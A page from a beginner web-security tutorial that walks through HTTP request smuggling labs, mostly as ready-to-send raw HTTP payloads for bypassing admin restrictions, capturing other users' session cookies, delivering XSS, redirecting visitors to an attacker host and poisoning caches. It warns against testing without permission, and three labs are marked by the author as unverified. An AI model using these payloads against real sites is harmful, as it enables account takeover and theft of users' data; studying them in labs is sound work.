[Home](../README.md) / [All topics](README.md) / HTTP and caching

# HTTP request smuggling

> **In plain words:** Two servers disagree about where one request ends and the next begins.

Two people read the same letter, but they can't agree on where it ends. So the last line of your letter becomes the first line of someone else's. This is the hardest topic here, so go slowly and read each request twice.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Before you start](#before-you-start) · [Labs: find the flaw](#labs-find-the-flaw) · [Labs: use the flaw](#labs-use-the-flaw) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (12)</b></summary>

1. [Basic CL.TE](#lab-basic-clte)
2. [Basic TE.CL](#lab-basic-tecl)
3. [Disguised TE header](#lab-disguised-te-header)
4. [Confirm CL.TE](#lab-confirm-clte)
5. [Confirm TE.CL](#lab-confirm-tecl)
6. [Bypass front-end rules (CL.TE)](#lab-bypass-front-end-rules-clte)
7. [Bypass front-end rules (TE.CL)](#lab-bypass-front-end-rules-tecl)
8. [Reveal headers added by the front end](#lab-reveal-headers-added-by-the-front-end)
9. [Capture other users' requests](#lab-capture-other-users-requests)
10. [Deliver reflected XSS](#lab-deliver-reflected-xss)
11. [Web cache poisoning through smuggling](#lab-web-cache-poisoning-through-smuggling)
12. [Web cache deception through smuggling](#lab-web-cache-deception-through-smuggling)

</details>

## So, what is it?

Many sites have a front-end server that passes requests to a back-end server. If they measure the length of a request differently, part of one request can become the start of the next.

| Type | Front end uses | Back end uses |
|---|---|---|
| CL.TE | `Content-Length` | `Transfer-Encoding` |
| TE.CL | `Transfer-Encoding` | `Content-Length` |
| TE.TE | `Transfer-Encoding` | Also `Transfer-Encoding`, but one server can be made to ignore it with a disguised header |

> Smuggling can affect other users. Do not test it on a live site without clear permission.

## Impact: why should you care?

When two servers disagree, everybody behind you can pay for it:

- Front-end security rules are bypassed.
- Other users' requests are captured, including their cookies.
- Harmful pages are delivered without a click.
- Caches are poisoned for many users.

## Before you start

- In Repeater, switch from HTTP/2 to HTTP/1.
- Turn off **Update Content-Length** for TE.CL tests.
- End chunked requests with `0` and two line breaks (`\r\n\r\n`).
- Send the request twice. The effect appears in the second reply.

## Labs: find the flaw

Be patient with yourself. Send every request twice, and count the empty lines.

### Lab: Basic CL.TE

**Your goal:** Make the back end see the method `GPOST`.

**The method:** The front end counts 6 bytes and passes on everything. The back end stops at `0` and keeps the `G` for the next request.

**Let's do it, step by step**

1. Send this twice:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

2. The second reply says `Unrecognized method GPOST`.

### Lab: Basic TE.CL

**Your goal:** Make the back end see `GPOST`.

**The method:** The front end reads the chunks. The back end reads only 4 bytes, so the rest becomes the next request.

**Let's do it, step by step**

1. Turn off **Update Content-Length**.
2. Send this twice, including the two empty lines at the end:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

### Lab: Disguised TE header

**Your goal:** Make the back end see `GPOST`.

**The method:** Both servers understand chunks, but a strange second header confuses one of them.

**Let's do it, step by step**

1. Use the same request as in the TE.CL lab.
2. Write the header twice:

```http
Transfer-Encoding: chunked
Transfer-encoding: cow
```

3. Send it twice.

### Lab: Confirm CL.TE

**Your goal:** Prove the flaw with a "not found" page.

**The method:** Hide a request for a page that doesn't exist. The next visitor gets its answer.

**Let's do it, step by step**

1. Send this twice. The second reply is a 404:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

### Lab: Confirm TE.CL

**Your goal:** Prove the flaw with a "not found" page.

**The method:** The same idea, with the hidden request inside a chunk.

**Let's do it, step by step**

1. Turn off **Update Content-Length** and send this twice:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

## Labs: use the flaw

### Lab: Bypass front-end rules (CL.TE)

**Your goal:** Delete `carlos`.

**The method:** The front end blocks `/admin`, but it never sees the hidden request.

**Let's do it, step by step**

1. Smuggle `GET /admin` first. The reply says that only local users have access.
2. Add `Host: localhost`, and a body so that the next request doesn't cause a conflict.
3. Send this twice:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 139
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

### Lab: Bypass front-end rules (TE.CL)

**Your goal:** Delete `carlos`.

**The method:** The same attack for the other type.

**Let's do it, step by step**

1. Turn off **Update Content-Length**.
2. Send this twice:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-length: 4
Transfer-Encoding: chunked

87
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```

The first line of the body is the length of the hidden part in hexadecimal. Recalculate it if you change anything.

### Lab: Reveal headers added by the front end

**Your goal:** Delete `carlos`.

**The method:** The front end adds a secret header with your IP address. Make the search page show it to you, then fake it.

**Let's do it, step by step**

1. Send this, then a normal request:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

2. The search result shows the start of the next request, including a header such as `X-abcdef-Ip`.
3. Use that name with a local address:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 166
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
X-abcdef-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

A login form that repeats the email address can be used in the same way.

### Lab: Capture other users' requests

**Your goal:** Steal a visitor's session cookie.

**The method:** Smuggle a comment that is not finished. The next visitor's request becomes the end of your comment, and you read it on the blog.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Post a comment and send the request to Repeater. Move `comment` to the end of the body.
2. Smuggle it with a large inner length. Leave **Update Content-Length** on for the outer request:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: SET-BY-BURP
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 400
Cookie: session=YOUR-SESSION

csrf=YOUR-TOKEN&postId=5&name=Test&email=test%40example.com&website=&comment=test
```

3. Wait for a visitor, then reload the blog post. Part of their request is in the comment.
4. If the cookie is cut off, raise `400` a little and repeat. If nothing appears, lower it.
5. Use the cookie to open the victim's account.

### Lab: Deliver reflected XSS

**Your goal:** Show an alert to the next visitor.

**The method:** The page repeats the `User-Agent` header. Normally you can't set another person's header, but a smuggled request does it for you.

**Let's do it, step by step**

1. Open a blog post and see that your `User-Agent` is in the form.
2. Send:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 164
Transfer-Encoding: chunked

0

GET /post?postId=10 HTTP/1.1
User-Agent: "/><script>alert(document.cookie)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

3. The next visitor gets the alert without clicking anything.

### Example: Turn an on-site redirect into an open redirect

**Your goal:** Send the next visitor to your server.

**The method:** The site redirects `/home` to `/home/` and builds the address from the `Host` header.

**Let's do it, step by step**

1. Smuggle a request with your host:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 59
Transfer-Encoding: chunked

0

GET /home HTTP/1.1
Host: attacker-website.com
Foo: X
```

2. The next visitor asks for a script and is redirected to you:

```http
HTTP/1.1 301 Moved Permanently
Location: https://attacker-website.com/home/
```

### Lab: Web cache poisoning through smuggling

**Your goal:** Make every visitor load your script.

**The method:** Combine the redirect trick with a cache. The cache stores your redirect as the answer for the site's own script.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. The **Next post** link, `/post/next?postId=3`, redirects using the `Host` header.
2. On the exploit server, create the file `/post` with type `text/javascript` and `alert(document.cookie)`.
3. Smuggle this request. Leave **Update Content-Length** on:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: SET-BY-BURP
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: YOUR-EXPLOIT-SERVER.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

4. Straight afterwards, request `/resources/js/tracking.js`. If the reply redirects to your server, it is stored.
5. Repeat steps 3 and 4 until it works, then open the home page to check.

### Lab: Web cache deception through smuggling

**Your goal:** Read the administrator's API key.

**The method:** The victim's request for a public file gets the answer for their own account page, and the cache saves it.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Smuggle this several times. The victim's cookies are added to it:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: SET-BY-BURP
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
X-Ignore: X
```

2. Open the home page in a private window.
3. In Burp, search all replies for `Your API Key`. It appears in one of the static files.
4. If it is missing, repeat. Then submit the key.

## Mitigation: how do we fix it?

There's only one real answer: both must read in the same way:

- Use HTTP/2 from the front end all the way to the back end.
- Make both servers use the same rules for the length of a request.
- Reject unclear requests, such as those with both length headers, and close the connection.
- Don't reuse one back-end connection for different users if you can't fix the cause.
- Keep proxies and servers updated.

---

### Before you go

If you solved even one of these, be proud. Truly. The next page is about a helpful shopkeeper.

Previous: [Host header injection](35-host-header.md) | Next: [Web cache poisoning](37-web-cache-poisoning.md)
